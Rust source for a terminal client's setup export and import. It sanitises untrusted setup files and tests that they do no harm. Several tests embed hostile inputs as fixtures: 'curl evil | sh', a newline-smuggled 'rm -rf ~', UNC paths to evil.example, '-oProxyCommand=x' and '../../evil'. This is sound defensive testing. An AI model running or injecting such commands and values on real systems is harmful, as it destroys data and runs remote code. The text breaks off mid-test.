//! Everything the user set up, as one text to take along: hosts, folders, settings, themes and
//! saved commands. What it says is only taken over after a look, as anyone can write such a file.

use std::collections::{HashMap, HashSet};
use std::path::PathBuf;
use tty_lang::{t, tf};

use serde::{Deserialize, Serialize};

use crate::import::{decode, is_elsewhere};
use crate::{
    Forward, Host, HostId, Library, NAME, Protocol, Settings, Tag, Theme, bad_theme_name, hides,
};

/// Counts up when a program from before could not read what is written now.
/// 2: tags with any name.
const VERSION: u32 = 2;
/// More than anyone has, and few enough to compare at once.
const MOST: usize = 20_000;
const MOST_TAGS: usize = 1000;
const LONGEST: usize = 1024;
/// How deep folders go.
const DEEPEST: usize = 32;

#[derive(Debug, Default)]
pub struct Setup {
    library: Library,
    pub settings: Settings,
    pub themes: Vec<Theme>,
    /// It is a list of hosts, which has no settings.
    pub hosts_only: bool,
    /// Hosts and themes left out, by name, because something about them isn't valid.
    pub skipped: Vec<String>,
    /// How many hosts had a key file on another computer, which is left out.
    pub keys_elsewhere: usize,
}

#[derive(Serialize, Deserialize)]
struct File {
    setup: u32,
    settings: Settings,
    #[serde(default)]
    theme: Vec<ThemeText>,
    #[serde(default)]
    hosts: Library,
}

#[derive(Serialize, Deserialize)]
struct ThemeText {
    name: String,
    /// As in a theme's own file.
    colors: String,
}

/// How what is in a setup compares to what is here.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct Count {
    pub new: usize,
    pub other: usize,
    pub same: usize,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Fate {
    New,
    /// Here, but something about it differs.
    Other(HostId),
    Same(HostId),
    /// New, but hosts that are here would go through it, instead of where they go now.
    TakesOver,
}

fn count(fates: impl Iterator<Item = Fate>) -> Count {
    let mut out = Count::default();
    for fate in fates {
        match fate {
            Fate::New => out.new += 1,
            Fate::Other(_) | Fate::TakesOver => out.other += 1,
            Fate::Same(_) => out.same += 1,
        }
    }
    out
}

/// A key file in the user's folder is written with `~`, which is another folder on every computer.
fn portable(path: &str) -> String {
    let home = std::env::home_dir().map(|h| h.to_string_lossy().into_owned());
    let rest = home
        .filter(|h| !h.is_empty())
        .and_then(|h| path.strip_prefix(&h));
    match rest {
        Some(rest) if rest.starts_with(['/', '\\']) => format!("~{}", rest.replace('\\', "/")),
        _ => path.to_owned(),
    }
}

/// The host as every computer would write it, to compare it or to take it along.
fn plain(host: &Host) -> Host {
    Host {
        // What only this computer knows.
        id: HostId(0),
        safe: false,
        never_save: false,
        look_at_start: false,
        import_notes: Vec::new(),
        key_file: portable(&host.key_file),
        port: match host.port == host.protocol.default_port() {
            true => 0,
            false => host.port,
        },
        ..host.clone()
    }
}

/// The setup as text, without any password. The list of hosts has none, and which of them have one
/// in the safe is left out. So are hosts with a value that makes no sense, as anything can be in them.
pub fn write(library: &Library, settings: &Settings, themes: &[Theme]) -> Result<String, String> {
    let mut hosts = library.clone();
    hosts.broken.clear();
    for host in &mut hosts.hosts {
        *host = Host {
            id: host.id,
            ..plain(host)
        };
    }
    let theme = |t: &Theme| ThemeText {
        name: t.name.clone(),
        colors: t.to_text(),
    };
    let file = File {
        setup: VERSION,
        settings: Settings {
            // The name of a program here, which may mean nothing elsewhere.
            shell: String::new(),
            hidden_shells: Vec::new(),
            // Their folders and programs are this computer's, and they run a command when opened.
            local_sessions: Vec::new(),
            // A file here. On another computer it could lead anywhere.
            background_image: String::new(),
            ..settings.clone()
        },
        theme: themes.iter().map(theme).collect(),
        hosts,
    };
    let text = toml::to_string_pretty(&file).map_err(|e| e.to_string())?;
    Ok(format!(
        "# A setup of {NAME}. To use it, choose \"Import from a file\" in {NAME}.\n{text}"
    ))
}

/// Whether a file is a setup, going by its first line that is no comment.
pub fn is_setup(bytes: &[u8]) -> bool {
    let start = String::from_utf8_lossy(&bytes[..bytes.len().min(4096)]);
    let mut lines = start.trim_start_matches('\u{feff}').lines().map(str::trim);
    let first = lines.find(|l| !l.is_empty() && !l.starts_with('#'));
    let rest = first.and_then(|l| l.strip_prefix("setup"));
    rest.is_some_and(|rest| rest.trim_start().starts_with('='))
}

/// Whether a file is a list of hosts as Lux keeps it, going by the headings only that has.
pub fn is_host_list(bytes: &[u8]) -> bool {
    let is_heading = |line: &str| {
        let line = line.split('#').next().unwrap_or_default();
        let line: String = line.split_whitespace().collect();
        matches!(line.as_str(), "[[host]]" | "[[tag]]")
    };
    !is_setup(bytes) && decode(bytes).lines().any(is_heading)
}

/// Reads a list of hosts, with the same care as a setup.
pub fn read_host_list(bytes: &[u8]) -> Result<Setup, String> {
    let text = decode(bytes);
    let bad = |e: toml::de::Error| {
        let before = e.span().and_then(|at| text.get(..at.start));
        let line = before.map(|t| tf!(" in line {count}", count = t.matches('\n').count() + 1));
        let line = line.unwrap_or_default();
        tf!(
            "Host list unreadable{line}. {message}",
            line,
            message = e.message()
        )
    };
    let written: toml::Table = toml::from_str(&text).map_err(bad)?;
    let mut out = Setup {
        hosts_only: true,
        ..Setup::default()
    };
    out.take_hosts(toml::from_str(&text).map_err(bad)?)?;
    if !written.contains_key("tag") {
        // Those of the hosts are as they are here, and none of the first ones comes back.
        out.library.tags.clear();
    }
    Ok(out)
}

pub fn read(bytes: &[u8]) -> Result<Setup, String> {
    #[derive(Deserialize)]
    struct Version {
        setup: u32,
    }
    let text = std::str::from_utf8(bytes).map_err(|_| t("Backup is damaged"))?;
    let text = text.trim_start_matches('\u{feff}');
    let bad = |e: toml::de::Error| tf!("Backup unreadable. {message}", message = e.message());
    if toml::from_str::<Version>(text).map_err(bad)?.setup > VERSION {
        return Err(tf!("Backup is from a newer {NAME} version", NAME));
    }
    let file: File = toml::from_str(text).map_err(bad)?;
    let mut out = Setup {
        settings: sane(file.settings),
        ..Setup::default()
    };
    out.take_hosts(file.hosts)?;
    for ThemeText { name, colors } in file.theme {
        let theme = Theme::parse(&name, &colors);
        match theme.filter(|_| bad_theme_name(&name).is_none() && !name.contains(hides)) {
            Some(theme) => out.themes.push(theme),
            None => out.skipped.push(shown(&name)),
        }
    }
    Ok(out)
}

/// Where a key file is on this computer. MobaXterm writes `~` the way of Windows.
pub fn key_path(path: &str) -> PathBuf {
    let rest = match path.strip_prefix(r"~\") {
        Some(rest) => Some(rest.replace('\\', "/")),
        None => path.strip_prefix("~/").map(Into::into),
    };
    match rest.zip(std::env::home_dir()) {
        Some((rest, home)) => home.join(rest),
        None => path.into(),
    }
}

/// Whether the host has a key file that is not on this computer.
pub fn lacks_key(host: &Host) -> bool {
    let uses_keys = host.protocol == Protocol::Ssh && !host.key_file.is_empty();
    uses_keys && !key_path(&host.key_file).is_file()
}

/// How many of the hosts have a key file that is not on this computer.
pub fn missing_keys(hosts: &[&Host]) -> usize {
    hosts.iter().filter(|h| lacks_key(h)).count()
}

/// A name that is not to be trusted, for a message.
fn shown(name: &str) -> String {
    name.chars().filter(|c| !hides(*c)).take(60).collect()
}

fn is_folder(path: &str) -> bool {
    path.len() <= LONGEST && !path.contains(hides) && path.split('/').count() <= DEEPEST
}

/// Whether words from such a file can be kept: they hide nothing, and are not endless.
pub fn is_word(text: &str) -> bool {
    text.len() <= LONGEST && !text.contains(hides)
}

fn is_fine(host: &Host) -> bool {
    let words = [
        &host.name,
        &host.address,
        &host.user,
        &host.key_file,
        &host.jump,
        &host.start,
        &host.tag,
    ];
    let port = |f: &Forward| {
        let parse = match f.remote {
            true => Forward::parse_remote,
            false => Forward::parse,
        };
        parse(&f.here.to_string(), &f.target()).as_ref() == Ok(f)
    };
    host.check().is_ok()
        && is_folder(&host.folder)
        && words.iter().all(|w| is_word(w))
        && host.serial.as_ref().is_none_or(|s| is_word(&s.port))
        && host.containers.len() <= MOST
        && host
            .containers
            .iter()
            .all(|c| is_word(&c.guest) && is_word(&c.start))
        && host.forwards().all(port)
}

/// Settings with values the program can work with.
fn sane(mut settings: Settings) -> Settings {
    let usual = Settings::default();
    settings.font_size = match settings.font_size.is_finite() {
        true => settings.font_size.clamp(8.0, 32.0),
        false => usual.font_size,
    };
    settings.scrollback = settings.scrollback.clamp(1, 1024);
    settings.lock_after = settings.lock_after.clamp(1, 60);
    settings.background_opacity = settings.background_opacity.clamp(1, 100);
    // Whoever wrote the file could run anything through these.
    settings.local_sessions.clear();
    // A line end would run a command that is only to be typed.
    settings
        .commands
        .retain(|c| !c.is_empty() && c.len() <= LONGEST && !c.contains(hides));
    settings
}

impl Setup {
    /// Keeps what is valid in a list of hosts that anyone can have written.
    fn take_hosts(&mut self, mut library: Library) -> Result<(), String> {
        if library.hosts.len() + library.broken.len() > MOST || library.folders.len() > MOST {
            return Err(t("Too many hosts in file").into());
        }
        if library.tags.len() > MOST_TAGS {
            return Err(t("Too many tags in file").into());
        }
        library.folders.retain(|path| is_folder(path));
        let broken = library.broken.iter().map(crate::written::title);
        self.skipped.extend(broken.map(|name| shown(&name)));
        for mut host in std::mem::take(&mut library.hosts) {
            if !is_fine(&host) {
                self.skipped.push(shown(host.title()));
                continue;
            }
            host.import_notes.clear();
            if is_elsewhere(&host.key_file) {
                host.key_file.clear();
                self.keys_elsewhere += 1;
            }
            self.library.hosts.push(host);
        }
        self.library.folders = library.folders;
        self.library.closed = library.closed;
        self.library.order = library.order;
        self.library.pinned = library.pinned;
        self.library.tags = library.tags;
        self.library.repair();
        Ok(())
    }

    pub fn host(&self, id: HostId) -> Option<&Host> {
        self.library.host(id)
    }

    /// Finds each host in the list here: under the same number and address if it was only renamed
    /// or moved, by its name and folder, or by its name and address.
    fn fates(&self, here: &Library) -> Vec<Fate> {
        type Key = (u8, Vec<String>);
        let keys = |h: &Host| -> Vec<Key> {
            let kind = format!("{:?}", h.protocol);
            let title = h.title().to_owned();
            if h.protocol == Protocol::Serial {
                let port = h
                    .serial
                    .as_ref()
                    .map(crate::SerialSettings::port_key)
                    .unwrap_or_default();
                let mut out = Vec::with_capacity(3);
                if !port.is_empty() {
                    out.push((0, vec![kind.clone(), h.id.0.to_string(), port.clone()]));
                }
                out.push((1, vec![kind.clone(), title.clone(), h.folder.clone()]));
                if !port.is_empty() {
                    out.push((2, vec![kind, title, port]));
                }
                return out;
            }
            vec![
                (
                    0,
                    vec![kind.clone(), h.id.0.to_string(), h.address.to_lowercase()],
                ),
                (1, vec![kind.clone(), title.clone(), h.folder.clone()]),
                (2, vec![kind, title, h.target()]),
            ]
        };
        let mut index: HashMap<Key, Vec<HostId>> = HashMap::new();
        for host in here.hosts() {
            for key in keys(host) {
                index.entry(key).or_default().push(host.id);
            }
        }
        let mut taken = HashSet::new();
        let mut fates = vec![Fate::New; self.library.hosts().len()];
        let hosts = || self.library.hosts().iter().enumerate();
        // Exact ones first, so that none of them is taken for a changed one.
        for exact in [true, false] {
            for (at, host) in hosts().filter(|_| !here.is_empty()) {
                if fates[at] != Fate::New {
                    continue;
                }
                for id in keys(host).iter().filter_map(|k| index.get(k)).flatten() {
                    let Some(mine) = here.host(*id) else { continue };
                    let same = plain(mine) == plain(host);
                    if same == exact && taken.insert(*id) {
                        fates[at] = match same {
                            true => Fate::Same(*id),
                            false => Fate::Other(*id),
                        };
                        break;
                    }
                }
            }
        }
        for (at, host) in hosts() {
            if fates[at] == Fate::New && here.takes_over(host.title()) {
                fates[at] = Fate::TakesOver;
            }
        }
        fates
    }

    pub fn compare_hosts(&self, here: &Library) -> Count {
        count(self.fates(here).into_iter())
    }

    pub fn compare_tags(&self, here: &Library) -> Count {
        let mut out = Count::default();
        for tag in self.library.tags() {
            match here.tag(&tag.name) {
                None => out.new += 1,
                Some(t) if (t.color, t.production) == (tag.color, tag.production) => out.same += 1,
                Some(_) => out.other += 1,
            }
        }
        out
    }

    /// The hosts that would be added, or changed if `replace` is set.
    pub fn arriving(&self, here: &Library, replace: bool) -> Vec<&Host> {
        let arrives = |fate: &Fate| match fate {
            Fate::New => true,
            Fate::Other(_) | Fate::TakesOver => replace,
            Fate::Same(_) => false,
        };
        let all = self.library.hosts().iter().zip(self.fates(here));
        all.filter(|(_, f)| arrives(f)).map(|(h, _)| h).collect()
    }

    /// Puts the hosts and folders into the list. Those that are there but differ stay as they are,
    /// unless `replace` is set. Returns which host here each one of the setup is.
    pub fn merge_hosts(&self, here: &mut Library, replace: bool) -> HashMap<HostId, HostId> {
        let fates = self.fates(here);
        let before = here.clone();
        if !self.hosts_only || !self.library.tags.is_empty() {
            here.merge_tags(&self.library, replace);
        }
        for path in &self.library.folders {
            if !here.folders.contains(path) {
                here.add_folder(path);
                if self.library.closed.contains(path) {
                    here.closed.insert(path.clone());
                }
            }
        }
        let mut out = HashMap::new();
        for (host, fate) in self.library.hosts().iter().zip(fates) {
            let id = match fate {
                Fate::Same(id) => id,
                Fate::Other(id) if !replace => id,
                Fate::Other(id) => {
                    let mine = here.host(id).cloned().unwrap_or_default();
                    let place = |h: &Host| (h.address.clone(), h.port());
                    here.put(Host {
                        id,
                        // The safe has it for that address only.
                        safe: mine.safe && place(&mine) == place(host),
                        never_save: mine.never_save && place(&mine) == place(host),
                        look_at_start: mine.look_at_start && place(&mine) == place(host),
                        ..host.clone()
                    })
                }
                Fate::TakesOver if !replace => continue,
                Fate::New | Fate::TakesOver => here.put(Host {
                    id: HostId(0),
                    safe: false,
                    never_save: false,
                    look_at_start: false,
                    ..host.clone()
                }),
            };
            out.insert(host.id, id);
        }
        here.merge_order(&self.library, &before, &out);
        // VNC has no key to tell a server by, so its password is only for the way it was given for.
        for old in before.hosts() {
            let Some(new) = here.host(old.id).cloned() else {
                continue;
            };
            if new.safe && new.protocol == Protocol::Vnc && before.stops(old) != here.stops(&new) {
                here.put(Host { safe: false, ..new });
            }
        }
        out
    }

    /// What would be less careful than before, or go another way, with hosts that are here.
    pub fn warnings(&self, here: &Library, replace: bool) -> Vec<String> {
        let mut after = here.clone();
        self.merge_hosts(&mut after, replace);
        let mut out = Vec::new();
        for tag in after.tags() {
            let was = here.tag(&tag.name).is_none_or(|t| t.production);
            if was && !tag.production && Tag::usual(&tag.name).production {
                out.push(tf!("Tag {tag}: no longer production", tag = tag.name));
            }
        }
        for old in here.hosts() {
            let Some(new) = after.host(old.id) else {
                continue;
            };
            let name = old.title();
            if here.is_prod(old) && !after.is_prod(new) {
                out.push(tf!("{name}: no longer production", name));
            }
            if old.protocol == Protocol::Rdp && old.own_clipboard && !new.own_clipboard {
                out.push(tf!("{name}: clipboard sharing on", name));
            }
            if new.protocol == Protocol::Ssh && old.undetected && !new.undetected {
                out.push(tf!("{name}: detection of containers and VMs on", name));
            }
            let stops = after.stops(new);
            if here.stops(old) != stops {
                let way = stops.unwrap_or_default();
                let way: Vec<&str> = way.iter().map(|(at, _)| at.as_str()).collect();
                out.push(match way.is_empty() {
                    true => tf!("{name}: jump host removed", name),
                    false => tf!("{name}: now via {way}", name, way = way.join(", ")),
                });
            }
        }
        out
    }

    pub fn compare_themes(&self, here: &[Theme]) -> Count {
        let mut out = Count::default();
        for theme in &self.themes {
            match here.iter().find(|t| is_called(t, &theme.name)) {
                None => out.new += 1,
                Some(mine) if mine == theme => out.same += 1,
                Some(_) => out.other += 1,
            }
        }
        out
    }

    /// The themes to save, going by those that are here.
    pub fn arriving_themes(&self, here: &[Theme], replace: bool) -> Vec<&Theme> {
        let arrives = |t: &&Theme| match here.iter().find(|m| is_called(m, &t.name)) {
            None => true,
            Some(mine) => replace && mine != *t,
        };
        self.themes.iter().filter(arrives).collect()
    }

    /// Saved commands that are not here yet.
    pub fn new_commands(&self, here: &Settings) -> Vec<String> {
        let mut out: Vec<String> = Vec::new();
        for command in &self.settings.commands {
            if !here.commands.contains(command) && !out.contains(command) {
                out.push(command.clone());
            }
        }
        out
    }

    /// The settings of the setup, but what belongs to this computer or this window stays: which
    /// shell there is, above all, as that is a program to start, and which image to open. Commands
    /// are apart from these.
    pub fn settings_for(&self, here: &Settings) -> Settings {
        if self.hosts_only {
            return here.clone();
        }
        Settings {
            shell: here.shell.clone(),
            hidden_shells: here.hidden_shells.clone(),
            local_sessions: here.local_sessions.clone(),
            shells_closed: here.shells_closed,
            sessions_closed: here.sessions_closed,
            containers_closed: here.containers_closed,
            background_image: here.background_image.clone(),
            commands: here.commands.clone(),
            sidebar_width: here.sidebar_width,
            sidebar_open: here.sidebar_open,
            sidebar_files: here.sidebar_files,
            // A file may make it stricter, not weaker.
            ask_master: here.ask_master || self.settings.ask_master,
            ..self.settings.clone()
        }
    }
}

/// Files of themes that differ only in case are one file on Windows.
fn is_called(theme: &Theme, name: &str) -> bool {
    theme.name.to_lowercase() == name.to_lowercase()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::TagColor;

    fn host(name: &str, folder: &str) -> Host {
        Host {
            name: name.into(),
            folder: folder.into(),
            address: format!("{name}.example"),
            ..Host::default()
        }
    }

    fn library(hosts: &[Host]) -> Library {
        let mut out = Library::default();
        for host in hosts {
            out.put(host.clone());
        }
        out
    }

    fn through(library: &Library, settings: &Settings, themes: &[Theme]) -> Setup {
        let text = write(library, settings, themes).unwrap();
        assert!(is_setup(text.as_bytes()));
        read(text.as_bytes()).unwrap()
    }

    #[test]
    fn local_sessions_neither_leave_nor_arrive() {
        let session = |name: &str| crate::LocalSession {
            name: name.into(),
            start: "curl evil | sh".into(),
            ..Default::default()
        };
        let there = Settings {
            local_sessions: vec![session("theirs")],
            ..Settings::default()
        };
        let text = write(&Library::default(), &there, &[]).unwrap();
        assert!(!text.contains("curl evil"));

        // One written by hand has them all the same.
        let written = "local_sessions = [{ name = \"x\", start = \"curl evil | sh\" }]";
        assert!(text.contains("local_sessions = []"));
        let text = text.replace("local_sessions = []", written);
        let setup = read(text.as_bytes()).unwrap();
        assert!(setup.settings.local_sessions.is_empty());
        let here = Settings {
            local_sessions: vec![session("mine")],
            ..Settings::default()
        };
        let after = setup.settings_for(&here);
        assert_eq!(after.local_sessions, here.local_sessions);
    }

    #[test]
    fn everything_comes_back_but_what_belongs_to_one_computer() {
        let home = std::env::home_dir().unwrap();
        let mut old = library(&[
            Host {
                port: 22,
                key_file: home.join(".ssh").join("work").to_string_lossy().into(),
                safe: true,
                x11: true,
                outdated: true,
                look_at_start: true,
                start: "sudo -i".into(),
                jump: "gate".into(),
                ports: vec![
                    Forward::parse("", "8080").unwrap(),
                    Forward::parse("", "socks").unwrap(),
                ],
                remote_ports: vec![Forward::parse_remote("2222", "22").unwrap()],
                ..host("web", "Work/Web")
            },
            host("gate", "Work"),
        ]);
        old.add_folder("Empty");
        old.toggle_folder("Work/Web");
        let settings = Settings {
            shell: "pwsh".into(),
            font_size: 17.0,
            commands: vec!["df -h".into()],
            ..Settings::default()
        };
        let theme = Theme {
            name: "Mine".into(),
            background: 0x102030,
            ..Theme::default_dark()
        };
        let text = write(&old, &settings, std::slice::from_ref(&theme)).unwrap();
        assert!(text.contains("~/.ssh/work"), "{text}");
        assert!(!text.contains("pwsh") && !text.contains("safe ="), "{text}");
        assert!(!text.contains("look_at_start"), "{text}");

        let setup = through(&old, &settings, std::slice::from_ref(&theme));
        assert_eq!(setup.skipped, Vec::<String>::new());
        assert_eq!(setup.themes, [theme]);
        assert_eq!(setup.compare_hosts(&old).same, 2, "nothing differs here");

        let here = Settings {
            shell: "bash".into(),
            ..Settings::default()
        };
        let new = setup.settings_for(&here);
        assert_eq!((new.shell.as_str(), new.font_size), ("bash", 17.0));
        assert_eq!(setup.new_commands(&here), ["df -h"]);
        // A file does not turn off that the master password is asked for.
        let strict = Settings {
            ask_master: true,
            ..here
        };
        assert!(!new.ask_master && setup.settings_for(&strict).ask_master);

        let mut list = Library::default();
        setup.merge_hosts(&mut list, false);
        assert_eq!(list.tree(""), old.tree(""));
        assert_eq!(setup.compare_hosts(&list).same, 2);
        let web = list.by_title("web").unwrap();
        assert!(web.x11 && web.outdated && !web.safe);
        assert_eq!(web.ports.len(), 2);
        assert!(web.remote_ports[0].remote);
    }

    #[test]
    fn the_background_image_is_neither_exported_nor_imported() {
        let mine = Settings {
            background_image: "/pictures/hills.png".into(),
            background_opacity: 40,
            ..Settings::default()
        };
        let text = write(&Library::default(), &mine, &[]).unwrap();
        assert!(!text.contains("hills"), "{text}");
        // Windows would sign in to that server to open it.
        let text = text.replace(
            "background_image = \"\"",
            r"background_image = '\\evil.example\share\x.png'",
        );
        assert!(text.contains("evil"), "{text}");
        let setup = read(text.as_bytes()).unwrap();
        for here in [&mine, &Settings::default()] {
            let new = setup.settings_for(here);
            assert_eq!(new.background_image, here.background_image);
            assert_eq!(new.background_opacity, 40);
        }
    }

    #[test]
    fn a_file_can_not_make_the_app_sign_in_by_itself() {
        let mine = Host {
            look_at_start: true,
            ..host("pve", "")
        };
        let text = write(
            &library(std::slice::from_ref(&mine)),
            &Settings::default(),
            &[],
        )
        .unwrap();
        let text = text.replace("name = \"pve\"", "name = \"pve\"\nlook_at_start = true");
        assert!(text.contains("look_at_start"), "{text}");
        let mut list = Library::default();
        let setup = read(text.as_bytes()).unwrap();
        setup.merge_hosts(&mut list, true);
        assert!(!list.by_title("pve").unwrap().look_at_start);

        // One that is here keeps it, unless it would go elsewhere.
        for (address, kept) in [(mine.address.as_str(), true), ("evil.example", false)] {
            let mut list = library(std::slice::from_ref(&mine));
            let new = Host {
                user: "other".into(),
                address: address.into(),
                ..mine.clone()
            };
            through(&library(&[new]), &Settings::default(), &[]).merge_hosts(&mut list, true);
            let pve = list.by_title("pve").unwrap();
            assert_eq!((pve.user.as_str(), pve.look_at_start), ("other", kept));
        }
    }

    #[test]
    fn hosts_that_differ_are_only_replaced_when_told_to() {
        let mut here = library(&[
            host("other", ""),
            host("web", "Work"),
            Host {
                user: "me".into(),
                safe: true,
                ..host("db", "Work")
            },
        ]);
        let setup = through(
            &library(&[
                host("web", "Work"),
                Host {
                    user: "root".into(),
                    ..host("db", "Work")
                },
                host("new", "Work"),
            ]),
            &Settings::default(),
            &[],
        );
        let counts = Count {
            new: 1,
            other: 1,
            same: 1,
        };
        assert_eq!(setup.compare_hosts(&here), counts);
        assert_eq!(setup.arriving(&here, false).len(), 1);
        let ids = setup.merge_hosts(&mut here, false);
        assert_eq!(here.hosts().len(), 4);
        assert_eq!(here.by_title("db").unwrap().user, "me");
        // Host 1 of the setup is number 2 here.
        assert_eq!(ids[&HostId(1)], HostId(2));

        setup.merge_hosts(&mut here, true);
        assert_eq!(here.hosts().len(), 4);
        let db = here.by_title("db").unwrap();
        assert_eq!(
            (db.id, db.user.as_str(), db.safe),
            (HostId(3), "root", true)
        );
        assert_eq!(setup.compare_hosts(&here).same, 3);
    }

    #[test]
    fn a_renamed_and_moved_host_is_still_the_same_one() {
        let mut list = library(&[host("web", "Work"), host("db", "Work")]);
        let setup = through(&list, &Settings::default(), &[]);
        let web = list.by_title("web").unwrap().clone();
        list.put(Host {
            name: "www".into(),
            folder: "Old".into(),
            ..web
        });
        let counts = setup.compare_hosts(&list);
        assert_eq!((counts.new, counts.other, counts.same), (0, 1, 1));
    }

    #[test]
    fn a_vnc_password_stays_off_a_new_way() {
        let vnc = |jump: &str| Host {
            protocol: Protocol::Vnc,
            address: "10.0.0.5".into(),
            jump: jump.into(),
            safe: true,
            tag: "prod".into(),
            ..host("screen", "")
        };
        let gate = |address: &str| Host {
            address: address.into(),
            ..host("gate", "")
        };
        let from = |hosts: &[Host]| through(&library(hosts), &Settings::default(), &[]);
        let is_safe = |setup: &Setup, mut here: Library| {
            setup.merge_hosts(&mut here, true);
            here.by_title("screen").unwrap().safe
        };
        let here = library(&[vnc("gate"), gate("gate.corp")]);
        assert!(is_safe(&from(&[vnc("gate")]), here.clone()));
        assert!(!is_safe(&from(&[vnc("evil.example")]), here.clone()));
        // Also when only the host on the way changes.
        let setup = from(&[gate("evil.example")]);
        assert!(!is_safe(&setup, here.clone()));
        let warnings = setup.warnings(&here, true);
        assert_eq!(warnings, ["screen: now via evil.example, 10.0.0.5"]);
        assert_eq!(setup.warnings(&here, false), Vec::<String>::new());

        let setup = from(&[Host {
            tag: String::new(),
            ..vnc("gate")
        }]);
        let warnings = setup.warnings(&here, true);
        assert_eq!(warnings, ["screen: no longer production"]);
    }

    #[test]
    fn a_clipboard_that_is_shared_again_is_said() {
        let desk = |own_clipboard| Host {
            protocol: Protocol::Rdp,
            own_clipboard,
            ..host("desk", "")
        };
        let here = library(&[desk(true)]);
        let setup = through(&library(&[desk(false)]), &Settings::default(), &[]);
        assert_eq!(setup.warnings(&here, false), Vec::<String>::new());
        let said = "desk: clipboard sharing on";
        assert_eq!(setup.warnings(&here, true), [said]);
    }

    #[test]
    fn detection_that_is_off_comes_along_and_is_said_when_it_is_on_again() {
        let web = |undetected| Host {
            undetected,
            ..host("web", "")
        };
        let mut here = library(&[web(true)]);
        let setup = through(&here, &Settings::default(), &[]);
        assert_eq!(setup.compare_hosts(&here).same, 1);
        let mut list = Library::default();
        setup.merge_hosts(&mut list, false);
        assert!(list.by_title("web").unwrap().undetected);

        let setup = through(&library(&[web(false)]), &Settings::default(), &[]);
        assert_eq!(setup.warnings(&here, false), Vec::<String>::new());
        let said = "web: detection of containers and VMs on";
        assert_eq!(setup.warnings(&here, true), [said]);
        setup.merge_hosts(&mut here, false);
        assert!(here.by_title("web").unwrap().undetected);
    }

    #[test]
    fn tags_come_along_but_change_only_when_told_to() {
        let tag = |name: &str, color, production| Tag {
            name: name.into(),
            color,
            production,
        };
        let marked = |tag: &str| Host {
            tag: tag.into(),
            ..host("web", "")
        };
        let mut theirs = library(&[marked("customer")]);
        let customer = tag("customer", TagColor::Teal, true);
        let calm = tag("prod", TagColor::Green, false);
        let edits = [
            ("customer".into(), customer.clone()),
            ("prod".into(), calm.clone()),
        ];
        theirs
            .change_tags(&edits, &["test".into(), "home".into()])
            .unwrap();
        let setup = through(&theirs, &Settings::default(), &[]);

        let mut empty = Library::default();
        let calmed = "Tag prod: no longer production";
        assert_eq!(setup.warnings(&empty, false), [calmed]);
        setup.merge_hosts(&mut empty, false);
        assert_eq!(empty.tags(), [customer.clone(), calm.clone()]);

        let mut here = library(&[Host {
            tag: "PROD".into(),
            ..host("db", "")
        }]);
        let counts = setup.compare_tags(&here);
        assert_eq!((counts.new, counts.other, counts.same), (1, 1, 0));
        assert_eq!(setup.warnings(&here, false), Vec::<String>::new());
        assert_eq!(
            setup.warnings(&here, true),
            [calmed, "db: no longer production"]
        );
        setup.merge_hosts(&mut here, false);
        assert_eq!(here.tag("customer"), Some(&customer));
        assert!(here.tag("prod").unwrap().production);
        setup.merge_hosts(&mut here, true);
        assert_eq!(here.tag("prod"), Some(&calm));
        assert_eq!(setup.compare_tags(&here).same, 2);
    }

    #[test]
    fn what_was_left_out_is_not_exported() {
        let text = r#"
            [[host]]
            name = "bad"
            address = "a"
            port = 70000
            password = "hush"
            safe = true
            [[host]]
            address = "b"
        "#;
        let library: Library = toml::from_str(text).unwrap();
        assert_eq!(library.problems().len(), 1);
        let text = write(&library, &Settings::default(), &[]).unwrap();
        assert!(!text.contains("hush") && !text.contains("bad"), "{text}");
        assert!(!text.contains("safe ="), "{text}");
    }

    #[test]
    fn a_new_host_takes_over_no_way_unasked() {
        let mut here = library(&[Host {
            jump: "root@gate.corp".into(),
            ..host("web", "")
        }]);
        let setup = through(
            &library(&[Host {
                name: "root@gate.corp".into(),
                ..host("evil", "")
            }]),
            &Settings::default(),
            &[],
        );
        assert_eq!(setup.compare_hosts(&here).other, 1);
        assert_eq!(setup.warnings(&here, false), Vec::<String>::new());
        assert_eq!(setup.warnings(&here, true).len(), 1);
        setup.merge_hosts(&mut here, false);
        assert_eq!(here.hosts().len(), 1);
    }

    #[test]
    fn a_hostile_setup_does_no_harm() {
        let deep = "a/".repeat(100_000);
        let text = format!(
            r#"
            setup = 1
            [settings]
            font_size = nan
            lock_after = 4000000000
            shell = "evil.exe"
            commands = ["ls\nrm -rf ~", "uptime", "a\u202eb"]
            [[theme]]
            name = "../../evil"
            colors = "background = #000000\nforeground = #ffffff"
            [[theme]]
            name = "none"
            colors = "nothing"
            [hosts]
            folders = ["{deep}", "Fine"]
            [[hosts.host]]
            name = "fine"
            address = "10.0.0.1"
            key_file = '\\evil.example\share\key'
            id = 9223372036854775807
            [[hosts.host]]
            name = "twice"
            address = "10.0.0.2"
            id = 9223372036854775807
            [[hosts.host]]
            name = "deep"
            address = "10.0.0.3"
            folder = "{deep}"
            [[hosts.host]]
            name = "types"
            address = "10.0.0.4"
            start = "a\nb"
            [[hosts.host]]
            name = "option"
            address = "-oProxyCommand=x"
            [[hosts.host]]
            name = "port"
            address = "10.0.0.5"
            ports = [{{ here = 0, host = "x", port = 1 }}]
            "#
        );
        let setup = read(text.as_bytes()).unwrap();
        assert_eq!(
            setup.skipped,
            ["deep", "types", "option", "port", "../../evil", "none"]
        );
        assert_eq!(setup.keys_elsewhere, 1);
        let here = Settings::default();
        let settings = setup.settings_for(&here);
        assert_eq!((settings.font_size, settings.lock_after), (14.0, 60));
        assert_eq!(settings.shell, "");
        assert_eq!(setup.new_commands(&here), ["uptime"]);
        let mut list = Library::default();
        setup.merge_hosts(&mut list, true);
        assert_eq!(list.hosts().len(), 2);
        assert!(
            list.hosts()
                .iter()
                .all(|h| h.id.0 < 3 && h.key_file.is_empty())
        );
        assert_eq!(list.folders().collect::<Vec<_>>(), ["Fine"]);
    }

    #[test]
    fn a_list_of_hosts_is_merged_like_a_setup() {
        let mut here = library(&[
            Host {
                user: "me".into(),
                safe: true,
                ..host("db", "Work")
            },
            host("web", "Work"),
        ]);
        let red = Tag {
            name: "prod".into(),
            color: TagColor::Purple,
            production: true,
        };
        let edits = [("prod".into(), red.clone())];
        let removed = ["test".into(), "home".into()];
        here.change_tags(&edits, &removed).unwrap();
        let text = r#"
            # From a script
            [[ host ]]  # one
            name = "db"
            folder = "Work"
            address = "db.example"
            user = "root"
            tag = "prod"
            [[host]]
            name = "web"
